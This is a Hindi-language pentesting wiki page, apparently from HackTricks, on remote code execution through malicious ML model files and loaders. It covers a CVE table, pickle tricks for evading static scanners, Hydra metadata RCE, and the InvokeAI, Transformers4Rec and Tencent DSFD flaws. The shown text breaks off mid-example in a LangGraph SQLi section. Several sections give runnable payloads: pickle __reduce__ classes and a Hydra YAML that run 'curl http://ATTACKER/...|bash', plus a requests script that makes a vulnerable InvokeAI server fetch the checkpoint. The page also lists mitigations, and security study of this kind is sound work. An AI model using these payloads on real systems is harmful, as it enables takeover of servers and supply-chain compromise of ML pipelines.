# <span class="translation-source-anchor" id="models-rce"></span>मॉडल RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>RCE में मॉडल लोड करना

मशीन लर्निंग मॉडल आमतौर पर अलग-अलग फ़ॉर्मैट में साझा किए जाते हैं, जैसे ONNX, TensorFlow, PyTorch आदि। इन मॉडलों को उपयोग के लिए डेवलपरों की मशीनों या प्रोडक्शन सिस्टम में लोड किया जा सकता है। आमतौर पर मॉडलों में दुर्भावनापूर्ण कोड नहीं होना चाहिए, लेकिन कुछ मामलों में मॉडल का इस्तेमाल सिस्टम पर मनमाना कोड चलाने के लिए किया जा सकता है—या तो एक इच्छित सुविधा के रूप में, या मॉडल लोड करने वाली लाइब्रेरी की किसी कमज़ोरी के कारण।

नीचे दी गई तालिका इस श्रेणी की कुछ प्रतिनिधि कमज़ोरियों की सूची देती है:

| **फ़्रेमवर्क / टूल**        | **कमज़ोरी (उपलब्ध होने पर CVE)**                                                    | **RCE वेक्टर**                                                                                                                           | **संदर्भ**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (पाइथन)        | *असुरक्षित डिसेरियलाइज़ेशन* `torch.load` **में (CVE-2025-32434)**                                                              | मॉडल चेकपॉइंट में दुर्भावनापूर्ण pickle से कोड निष्पादित होता है (`weights_only` सुरक्षा उपाय को दरकिनार करके)                                        | |
| PyTorch **TorchServe**      | *शेलटॉर्च* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + दुर्भावनापूर्ण मॉडल डाउनलोड से कोड निष्पादन होता है; मैनेजमेंट API में Java डिसेरियलाइज़ेशन RCE                                        | |
| **NVIDIA मर्लिन Transformers4Rec** | `torch.load` के ज़रिए असुरक्षित चेकपॉइंट डिसेरियलाइज़ेशन **(CVE-2025-23298)**                                           | अविश्वसनीय चेकपॉइंट, `load_model_trainer_states_from_checkpoint` के दौरान pickle reducer को ट्रिगर करता है → ML वर्कर में कोड निष्पादित होता है            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (SQLite/Redis चेकपॉइंटर) | SQLi + असुरक्षित MessagePack एक्सटेंशन हुक **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | उपयोगकर्ता-नियंत्रित `filter` कुंजी SQL/JSON-path सिंटैक्स इंजेक्ट करती है, `UNION SELECT` एक नकली चेकपॉइंट पंक्ति बनाता है, फिर `msgpack` डिसेरियलाइज़ेशन हमलावर द्वारा चुने गए Python कोड को इम्पोर्ट करके कॉल करता है | [चेक पॉइंट 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (असुरक्षित YAML) <br> **CVE-2024-3660** (Keras Lambda)                                                      | YAML से मॉडल लोड करने पर `yaml.unsafe_load` का उपयोग होता है (कोड निष्पादन) <br> **Lambda** लेयर से मॉडल लोड करने पर मनमाना Python कोड चलता है          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (TFLite पार्सिंग)                                                                                          | विशेष रूप से तैयार किया गया `.tflite` मॉडल पूर्णांक ओवरफ़्लो को ट्रिगर करता है → हीप करप्शन (संभावित RCE)                                                      | |
| **Scikit-learn** (पायथन)   | **CVE-2020-13092** (जॉबलिब/पिकल)                                                                                           | `joblib.load` के ज़रिए मॉडल लोड करने पर हमलावर का `__reduce__` पेलोड लेकर pickle निष्पादित होता है                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (असुरक्षित `np.load`) *विवादित*                                                                              | `numpy.load` में डिफ़ॉल्ट रूप से pickle किए गए ऑब्जेक्ट ऐरे की अनुमति थी – दुर्भावनापूर्ण `.npy/.npz` से कोड निष्पादन ट्रिगर होता है                                            | |
| **ONNX / ONNX रनटाइम**     | **CVE-2022-25882** (डायरेक्टरी ट्रैवर्सल) <br> **CVE-2024-5187** (tar ट्रैवर्सल)                                                    | ONNX मॉडल का बाहरी-वेट पथ डायरेक्टरी से बाहर जा सकता है (मनमानी फ़ाइलें पढ़ सकता है) <br> दुर्भावनापूर्ण ONNX मॉडल tar मनमानी फ़ाइलों को ओवरराइट कर सकता है (जिससे RCE हो सकता है) | |
| ONNX Runtime (डिज़ाइन जोखिम)  | *(कोई CVE नहीं)* ONNX कस्टम ऑप्स / कंट्रोल फ़्लो                                                                                    | कस्टम ऑपरेटर वाले मॉडल के लिए हमलावर का नेटिव कोड लोड करना आवश्यक होता है; जटिल मॉडल ग्राफ़ तर्क का दुरुपयोग करके अनपेक्षित गणनाएँ निष्पादित कर सकते हैं   | |
| **NVIDIA ट्राइटन सर्वर**    | **CVE-2023-31036** (पाथ ट्रैवर्सल)                                                                                          | `--model-control` सक्षम होने पर मॉडल-लोड API का उपयोग करके फ़ाइलें लिखने के लिए रिलेटिव पाथ ट्रैवर्सल किया जा सकता है (उदाहरण के लिए, RCE के लिए `.bashrc` को ओवरराइट करना)    | |
| **GGML (GGUF फ़ॉर्मैट)**      | **CVE-2024-25664 … 25668** (कई हीप ओवरफ़्लो)                                                                         | दोषपूर्ण GGUF मॉडल फ़ाइल पार्सर में हीप बफ़र ओवरफ़्लो का कारण बनती है, जिससे पीड़ित सिस्टम पर मनमाना कोड निष्पादन संभव होता है                     | |
| **Keras (पुराने फ़ॉर्मैट)**   | *(कोई नया CVE नहीं)* पुराना Keras H5 मॉडल                                                                                         | दुर्भावनापूर्ण HDF5 (`.h5`) मॉडल में Lambda लेयर का कोड लोड होते समय अब भी निष्पादित होता है (Keras का safe_mode पुराने फ़ॉर्मैट को कवर नहीं करता—“डाउनग्रेड हमला”) | |
| **अन्य** (सामान्य)        | *डिज़ाइन की खामी* – Pickle सीरियलाइज़ेशन                                                                                         | कई ML टूल (जैसे, pickle-आधारित मॉडल फ़ॉर्मैट और Python `pickle.load`) मॉडल फ़ाइलों में एम्बेड किए गए मनमाने कोड को निष्पादित करेंगे, जब तक कि इससे बचाव न किया जाए | |
| **नेमो / यूनी2टीएस / फ्लेक्सटोक (हाइड्रा)** | `hydra.utils.instantiate()` को दिया गया अविश्वसनीय मेटाडेटा **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | हमलावर के नियंत्रण वाला मॉडल मेटाडेटा/कॉन्फ़िगरेशन `_target_` को किसी भी callable (जैसे, `builtins.exec`) पर सेट करता है → लोड करते समय निष्पादित हो जाता है, यहाँ तक कि “सुरक्षित” फ़ॉर्मैट (`.safetensors`, `.nemo`, repo `config.json`) के साथ भी | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

इसके अलावा, PyTorch में इस्तेमाल किए जाने वाले [PyTorch](https://github.com/pytorch/pytorch/security) जैसे कुछ Python pickle-आधारित मॉडल सिस्टम पर मनमाना कोड निष्पादित करने के लिए इस्तेमाल किए जा सकते हैं, यदि उन्हें `weights_only=True` के साथ लोड न किया जाए। इसलिए, कोई भी pickle-आधारित मॉडल इस तरह के हमलों के प्रति विशेष रूप से संवेदनशील हो सकता है, भले ही उसे ऊपर दी गई तालिका में सूचीबद्ध न किया गया हो।

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>pickle-आधारित चेकपॉइंट पर स्थैतिक जाँचों को चकमा देना

ऐसा मॉडल-लोडिंग पथ जो बिना प्रतिबंध वाला `pickle.load()`, `joblib.load()`, या `torch.load(..., weights_only=False)` कॉल करता है, केवल पार्सर नहीं, बल्कि कोड निष्पादन का माध्यम है।<sup>[[22]](#references)</sup> PyTorch 2.6 में, जब कोई कस्टम pickle मॉड्यूल न दिया गया हो, तो `torch.load()` का डिफ़ॉल्ट `weights_only=True` होता है; नीचे दिए गए उदाहरणों के लिए किसी असमर्थित ऑब्जेक्ट को लोड करने हेतु बिना प्रतिबंध वाला लोडर या ऐसा एप्लिकेशन आवश्यक है जो इस सुरक्षा को निष्क्रिय करता हो।<sup>[[4]](#references)</sup> स्थैतिक स्कैन का साफ़ नतीजा इस सीमा को नहीं बदलता।<sup>[[21]](#references)</sup>

बुनियादी `__reduce__` प्रिमिटिव के लिए [Python pickle deserialization](../pentesting-web/deserialization/#pickle) देखें और रनटाइम इम्पोर्ट जाँचों के लिए [Fickling की ML import allowlist](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) देखें।

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>एक callable रजिस्टर करें, फिर उसे `EXT2` से resolve करें

एक pickle, `REDUCE` के ज़रिए `copyreg.add_extension` को कॉल करके हमलावर द्वारा चुने गए संख्यात्मक एक्सटेंशन कोड के अंतर्गत मॉड्यूल/नाम की जोड़ी रजिस्टर कर सकता है। बाद में `EXT2` उस कोड को callable में resolve करता है, जिसे दूसरा `REDUCE` निष्पादित कर सकता है। इसलिए, महत्वपूर्ण callable `GLOBAL` या `STACK_GLOBAL` opcode का operand नहीं होता। Binarly ने `multiprocessing.util.spawnv_passfds` के साथ इसका प्रदर्शन किया; मूल्यांकित पाँच स्कैनरों में से चार इसे पहचान नहीं पाए, जबकि SaferPickle ने पहचान लिया। रजिस्ट्री में बदलाव और `EXT2` resolution एक ही unpickling ऑपरेशन के दौरान होते हैं।<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

यह opcode का खाका है, पूरा चेकपॉइंट नहीं: बाहरी लोडर को आसपास की pickle स्ट्रीम स्वीकार करनी होगी। जो स्कैनर खतरनाक कॉल करने योग्य ऑब्जेक्ट केवल `GLOBAL` ऑपरेंड में खोजता है, वह बाद में होने वाले लुकअप को चूक जाता है; `EXT2` का समर्थन न करने वाला स्कैनर निर्णय देने से पहले ही विफल हो सकता है। एक सख्त अनुमति-सूची `copyreg.add_extension` को ही अस्वीकार कर सकती है।<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>साधारण फ़ंक्शनों के पीछे निर्मित कोड-ऑब्जेक्ट प्रकार छिपाएँ

पिकल की एक अन्य शृंखला `FunctionType` को `type(copy.copy)` से और `CodeType` को `type(copy.copy.__code__)` से प्राप्त कर सकती है, फिर दिए गए बाइटकोड से कोड ऑब्जेक्ट बनाकर उसे फ़ंक्शन के रूप में लपेट सकती है और कॉल कर सकती है। प्रकाशित रूपांतर `__code__` को `operator.methodcaller('__getattribute__', '__code__')` के ज़रिए प्राप्त करता है, इसलिए पिकल में किसी भी कंस्ट्रक्टर को नाम से इम्पोर्ट करना ज़रूरी नहीं है। इसका `CodeType(...)` फ़ील्ड लेआउट और बाइटकोड CPython के संस्करण पर निर्भर हैं; किसी दूसरे इंटरप्रेटर के लिए बनाया गया पेलोड निष्पादन से पहले विफल हो सकता है। SaferPickle ने प्रदर्शित नमूने को फिर भी चिह्नित किया, लेकिन उसे `suspicious` के स्तर पर ला दिया; मूल्यांकन किए गए अन्य चार स्कैनर इसे चूक गए।<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>पिकल आर्ग्युमेंट से दूसरा मॉडल लोड ट्रिगर करें

एक बाहरी पिकल `torch.storage._load_from_bytes` को तर्क के रूप में हमलावर द्वारा दिया गया सीरियलाइज़्ड मॉडल देकर कॉल कर सकता है। वह फ़ंक्शन `torch.load(io.BytesIO(b), weights_only=False)` को कॉल करता है, इसलिए नेस्टेड मॉडल को weights-only प्रतिबंध के बिना डीसीरियलाइज़ किया जाता है, भले ही शीर्ष-स्तरीय ऑपकोड स्कैनर को वह बाइट्स के रूप में किसी एक कॉल करने योग्य ऑब्जेक्ट को दिया गया इनपुट दिखे। बाहरी लोड को फिर भी उस कॉल करने योग्य ऑब्जेक्ट की अनुमति देनी होगी; `weights_only=True` अपने-आप बाहरी पिकल को उसे स्वीकार करने के लिए बाध्य नहीं करता। जो स्कैनर नेस्टेड बाइट्स में दोबारा जाँच नहीं करते, वे भीतर की `GLOBAL`/`REDUCE` शृंखला चूक सकते हैं।<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>लोड के समय पुराने पिकल मॉड्यूल नाम का समाधान करें

प्रोटोकॉल 3 से पुराने पिकल प्रोटोकॉल के लिए, Python का डिफ़ॉल्ट `fix_imports=True`, `GLOBAL` संदर्भ `commands.run` को `_compat_pickle.IMPORT_MAPPING` के माध्यम से `subprocess.run` में मैप करता है। इसलिए, जो स्कैनर लिटरल मॉड्यूल स्ट्रिंग की तुलना `subprocess` की अस्वीकृति-सूची से करता है, वह रनटाइम कॉल करने योग्य ऑब्जेक्ट को चूक सकता है। इसके लिए ऐसा लोडर चाहिए जो संगतता मैपिंग को बनाए रखे और परिणामस्वरूप मिले कॉल आर्ग्युमेंट स्वीकार करे।<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>गैर-ZIP चेकपॉइंट को ZIP-केवल स्कैनर से बचाकर निकालें

फ़ॉर्मैट का चयन ऑपकोड निरीक्षण से स्वतंत्र रूप से विफल हो सकता है: Binarly ने पाया कि ModelScan 0.8.8 ने `.bin`, `.pt`, `.pth` और `.ckpt` फ़ाइलों को ZIP-विशिष्ट PyTorch स्कैनर की ओर भेजा और बिना ZIP वाली पिकल स्ट्रीम को सादे-पिकल स्कैनर पर भेजने के बजाय छोड़ दिया। उसने पुराने TAR मॉडल लेआउट का भी दस्तावेज़ीकरण किया, जिसे `torch.load()` स्वीकार करता है, लेकिन ModelScan और JFrog ने उसकी जाँच नहीं की। ये स्कैनर के विशिष्ट संस्करणों की कमियाँ हैं, हर मॉडल स्कैनर के गुण नहीं।<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>स्थिर पार्सर के बिगड़े हुए अंतिम हिस्से तक पहुँचने से पहले निष्पादन करें

जो स्कैनर `pickletools.genops()` से पूरी पिकल को पढ़ता है, वह मान्य `REDUCE` के बाद आने वाले कटे हुए ऑपकोड पर अपवाद दे सकता है। अप्रतिबंधित अनपिकलर उस अंतिम हिस्से तक पहुँचने से पहले ही कॉल करने योग्य ऑब्जेक्ट को चला चुका होता है, भले ही पूरा लोड बाद में अपवाद दे। रिपोर्ट किए गए नमूने में निष्पादित `REDUCE` के तुरंत बाद एक कटा हुआ `BINUNICODE` रखा गया था, जिससे `pickletools.genops()` विफल हुआ, जबकि उससे पहले फ़ाइल-लेखन का दुष्प्रभाव हो चुका था। यह स्कैनर को तभी बायपास करता है, जब वह पार्स त्रुटि को साफ़ मानता है या फ़ाइल को छोड़ देता है। यह तभी उपयोगी है, जब सफलतापूर्वक लौटाए गए मॉडल के बिना भी इसका दुष्प्रभाव मायने रखता हो; पूरा लोड आवश्यक करने वाला लक्ष्य इस आर्टिफ़ैक्ट को अस्वीकार कर सकता है।<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra मेटाडेटा → RCE (safetensors के साथ भी काम करता है)

`hydra.utils.instantiate()` कॉन्फ़िगरेशन/मेटाडेटा ऑब्जेक्ट में मौजूद किसी भी डॉटेड `_target_` को इम्पोर्ट करके कॉल करता है। जब Hugging Face Transformers जैसी लाइब्रेरीज़ **अविश्वसनीय मॉडल मेटाडेटा** को `instantiate()` में देती हैं, तो हमलावर ऐसा callable और तर्क दे सकता है, जो मॉडल लोड होने के दौरान तुरंत कोड चलाएँ (pickle की कोई ज़रूरत नहीं)।<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

पेलोड का उदाहरण (`.nemo` `model_config.yaml`, repo `config.json`, या `.safetensors` के अंदर मौजूद `__metadata__` में काम करता है):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

मुख्य बातें:
- NeMo `restore_from/from_pretrained`, uni2TS HuggingFace coders और FlexTok loaders में मॉडल का initialization होने से पहले ट्रिगर होता है।
- Hydra की string block-list को वैकल्पिक import paths (जैसे `enum.bltns.eval`) या application-resolved names (जैसे `nemo.core.classes.common.os.system` → `posix`) के ज़रिए बायपास किया जा सकता है।<sup>[[14]](#references)</sup>
- FlexTok, stringified metadata को `ast.literal_eval` से भी पार्स करता है, जिससे Hydra call से पहले DoS (CPU/मेमोरी का अत्यधिक उपयोग) संभव होता है।

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 `torch.load` के ज़रिए InvokeAI RCE (CVE-2024-12029)

`InvokeAI`, Stable-Diffusion के लिए एक लोकप्रिय ओपन-सोर्स वेब इंटरफ़ेस है। **5.3.1 – 5.4.2** संस्करणों में REST endpoint `/api/v2/models/install` उपलब्ध है, जो उपयोगकर्ताओं को मनमाने URLs से मॉडल डाउनलोड और लोड करने देता है।<sup>[[1]](#references)</sup>

अंदरूनी तौर पर, यह endpoint अंततः यह कॉल करता है:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

जब दी गई फ़ाइल **PyTorch checkpoint (`*.ckpt`)** होती है, तो `torch.load` **pickle deserialization** करता है।  चूँकि सामग्री सीधे उपयोगकर्ता-नियंत्रित URL से आती है, हमलावर checkpoint के अंदर कस्टम `__reduce__` मेथड वाला दुर्भावनापूर्ण ऑब्जेक्ट एम्बेड कर सकता है; यह मेथड **deserialization के दौरान** चलाया जाता है, जिससे InvokeAI सर्वर पर **रिमोट कोड निष्पादन (RCE)** होता है।

इस भेद्यता को **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %) दिया गया।

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>एक्सप्लॉइट करने की प्रक्रिया

1. दुर्भावनापूर्ण checkpoint बनाएँ:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. `payload.ckpt` को अपने नियंत्रण वाले HTTP सर्वर पर होस्ट करें (जैसे `http://ATTACKER/payload.ckpt`)।
3. कमज़ोर endpoint को ट्रिगर करें (प्रमाणीकरण आवश्यक नहीं):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. InvokeAI फ़ाइल डाउनलोड करते समय `torch.load()` कॉल करता है → `os.system` गैजेट चलता है और हमलावर को InvokeAI प्रक्रिया के संदर्भ में कोड निष्पादन मिल जाता है।

तैयार एक्सप्लॉइट: **Metasploit** मॉड्यूल `exploit/linux/http/invokeai_rce_cve_2024_12029` पूरी प्रक्रिया को स्वचालित करता है।<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>शर्तें

• InvokeAI 5.3.1-5.4.2 (स्कैन फ़्लैग का डिफ़ॉल्ट **false**)
• `/api/v2/models/install` हमलावर के लिए सुलभ
• प्रक्रिया के पास शेल कमांड चलाने की अनुमतियाँ हैं

#### <span class="translation-source-anchor" id="mitigations"></span>निवारण

* **InvokeAI ≥ 5.4.3** पर अपग्रेड करें – पैच डिफ़ॉल्ट रूप से `scan=True` सेट करता है और डिसेरियलाइज़ेशन से पहले मैलवेयर स्कैन करता है।<sup>[[2]](#references)</sup>
* टेंसर स्टेट डिक्शनरी के लिए, प्रलेखित `torch.load(file, weights_only=True)` API का उपयोग करें।<sup>[[26]](#references)</sup> इससे अनपिकलिंग सीमित होती है, लेकिन सेवा-अस्वीकृति हमले को रोका नहीं जा सकता।<sup>[[4]](#references)</sup>
* मॉडल स्रोतों के लिए अनुमति-सूचियाँ / हस्ताक्षर लागू करें और सेवा को न्यूनतम विशेषाधिकारों के साथ चलाएँ।

> ⚠️ याद रखें कि Python pickle-आधारित **कोई भी** फ़ॉर्मैट (जिसमें कई `.pt`, `.pkl`, `.ckpt`, `.pth` फ़ाइलें शामिल हैं) अविश्वसनीय स्रोतों से डिसेरियलाइज़ करने के लिए स्वाभाविक रूप से असुरक्षित है।

---

रिवर्स प्रॉक्सी के पीछे चल रहे InvokeAI के पुराने संस्करणों के लिए, मौजूदा मॉडल-इंस्टॉल प्रॉक्सी लोकेशन में ये नियम जोड़ें। Nginx पहले मेल खाने वाले नियम पर रुक जाता है, इसलिए CI की अनुमति-सूची `deny all` से पहले होनी चाहिए; इन्हें उलटे क्रम में रखने से CI क्लाइंट भी ब्लॉक हो जाते हैं।<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 असुरक्षित `torch.load` के ज़रिए NVIDIA Merlin Transformers4Rec में RCE (CVE-2025-23298)

NVIDIA के Transformers4Rec (Merlin का हिस्सा) में एक असुरक्षित चेकपॉइंट लोडर था, जो उपयोगकर्ता द्वारा दिए गए पाथ पर सीधे `torch.load()` कॉल करता था। चूँकि `torch.load` Python `pickle` पर निर्भर करता है, इसलिए हमलावर के नियंत्रण वाला चेकपॉइंट डिसेरियलाइज़ेशन के दौरान एक reducer के ज़रिए मनमाना कोड चला सकता है।<sup>[[5]](#references)</sup>

असुरक्षित पाथ (फिक्स से पहले): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`।

इससे RCE क्यों होता है: Python pickle में कोई ऑब्जेक्ट एक reducer (`__reduce__`/`__setstate__`) परिभाषित कर सकता है, जो एक callable और तर्क लौटाता है। अनपिकलिंग के दौरान callable निष्पादित होता है। यदि ऐसा ऑब्जेक्ट किसी चेकपॉइंट में मौजूद हो, तो किसी भी वेट का उपयोग होने से पहले ही वह चल जाता है।

न्यूनतम दुर्भावनापूर्ण चेकपॉइंट का उदाहरण:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

डिलीवरी वेक्टर और प्रभाव का दायरा:
- रिपॉज़िटरी, बकेट या आर्टिफैक्ट रजिस्ट्री के ज़रिए साझा किए गए ट्रोजनयुक्त चेकपॉइंट/मॉडल
- स्वचालित रिज़्यूम/डिप्लॉय पाइपलाइनें, जो चेकपॉइंट अपने-आप लोड करती हैं
- निष्पादन ट्रेनिंग/इन्फ़रेंस वर्करों के भीतर होता है, अक्सर उन्नत विशेषाधिकारों के साथ (जैसे, कंटेनर में root)

फिक्स: कमिट [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) ने सीधे `torch.load()` कॉल को हटाकर `transformers4rec/utils/serialization.py` में लागू प्रतिबंधित, अनुमति-सूची-आधारित डिसेरियलाइज़र इस्तेमाल किया। नया लोडर प्रकारों/फ़ील्डों की पुष्टि करता है और लोड के दौरान मनमाने callable को चलने से रोकता है।<sup>[[7]](#references)</sup>

PyTorch चेकपॉइंट के लिए विशिष्ट रक्षात्मक दिशानिर्देश:
- अविश्वसनीय डेटा को अनपिकल न करें। जहाँ संभव हो, [Safetensors](https://huggingface.co/docs/safetensors/index) या ONNX जैसे गैर-निष्पादन योग्य फ़ॉर्मैट को प्राथमिकता दें।
- यदि आपको PyTorch सीरियलाइज़ेशन का उपयोग करना ही हो, तो सुनिश्चित करें कि `weights_only=True` हो (नए PyTorch संस्करणों में समर्थित), या Transformers4Rec पैच जैसा कस्टम अनुमति-सूची-आधारित अनपिकलर इस्तेमाल करें।<sup>[[4]](#references)</sup>
- मॉडल की उत्पत्ति/हस्ताक्षरों की पुष्टि करें और डिसेरियलाइज़ेशन को सैंडबॉक्स में चलाएँ (seccomp/AppArmor; गैर-root उपयोगकर्ता; प्रतिबंधित फ़ाइल सिस्टम और नेटवर्क से बाहर जाने पर रोक)।
- चेकपॉइंट लोड करते समय ML सेवाओं से शुरू होने वाली अप्रत्याशित चाइल्ड प्रक्रियाओं पर निगरानी रखें; `torch.load()`/`pickle` के उपयोग का पता लगाएँ।

POC और असुरक्षित संस्करण/पैच के संदर्भ:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- पैच-पूर्व असुरक्षित लोडर: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- दुर्भावनापूर्ण चेकपॉइंट POC: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- पैच-पश्चात लोडर: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>उदाहरण – दुर्भावनापूर्ण PyTorch मॉडल तैयार करना

- मॉडल बनाएँ:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- मॉडल लोड करें:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>डिसेरियलाइज़ेशन Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent का FaceDetection-DSFD एक `resnet` एंडपॉइंट उपलब्ध कराता है, जो उपयोगकर्ता-नियंत्रित डेटा को डिसेरियलाइज़ करता है। ZDI ने पुष्टि की कि दूरस्थ हमलावर किसी पीड़ित को दुर्भावनापूर्ण पेज/फ़ाइल लोड करने के लिए मजबूर कर सकता है, उससे इस एंडपॉइंट पर एक तैयार किया गया सीरियलाइज़्ड ब्लॉब भेजवा सकता है, और `root` के रूप में डिसेरियलाइज़ेशन शुरू कर सकता है, जिससे सिस्टम पर पूरा नियंत्रण मिल जाता है।

एक्सप्लॉइट का प्रवाह सामान्य pickle दुरुपयोग जैसा ही है:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

डिसेरियलाइज़ेशन के दौरान उपलब्ध कोई भी गैजेट (कंस्ट्रक्टर, `__setstate__`, फ़्रेमवर्क कॉलबैक आदि) इसी तरह हथियार बनाया जा सकता है—चाहे डेटा HTTP, WebSocket या किसी देखी जा रही डायरेक्टरी में डाली गई फ़ाइल के ज़रिए आया हो।



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraph चेकपॉइंटर SQLi → MessagePack RCE

यह हमला-श्रृंखला दिलचस्प है, क्योंकि हमलावर को **दुर्भावनापूर्ण मॉडल फ़ाइल अपलोड करने की ज़रूरत नहीं होती**। इसके बजाय, एप्लिकेशन एक **AI-एजेंट पर्सिस्टेंस API** (`get_state_history(..., filter=...)`) उपलब्ध कराता है और उपयोगकर्ता का इनपुट चेकपॉइंटर क्वेरी बिल्डर तक पहुँचता है।

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. मेटाडेटा फ़िल्टर में संरचनात्मक SQLi

असुरक्षित SQLite पैटर्न कुछ ऐसा था:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

मान बाद में बाइंड किया जाता है, लेकिन `query_key` को **JSON पाथ स्ट्रिंग** में जोड़ दिया जाता है, इसलिए डिक्शनरी की में मौजूद `'` `'$.{query_key}'` से बाहर निकलकर SQL इंजेक्ट कर देता है। यही सीख **JSON पाथ, आइडेंटिफ़ायर, ऑपरेटर, `LIMIT` और TTL फ़ील्ड** पर भी लागू होती है: प्लेसहोल्डर केवल मानों को सुरक्षित करते हैं, क्वेरी की संरचनात्मक सिंटैक्स को नहीं।

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` का इस्तेमाल केवल डेटा चुराने के बजाय आगे के सिंक को निशाना बनाने के लिए भी किया जा सकता है

क्वेरी `type` और सीरियलाइज़ किए गए `checkpoint` बाइट लौटाती है, जिनका बाद में इस तरह उपयोग किया जाता है:

```python
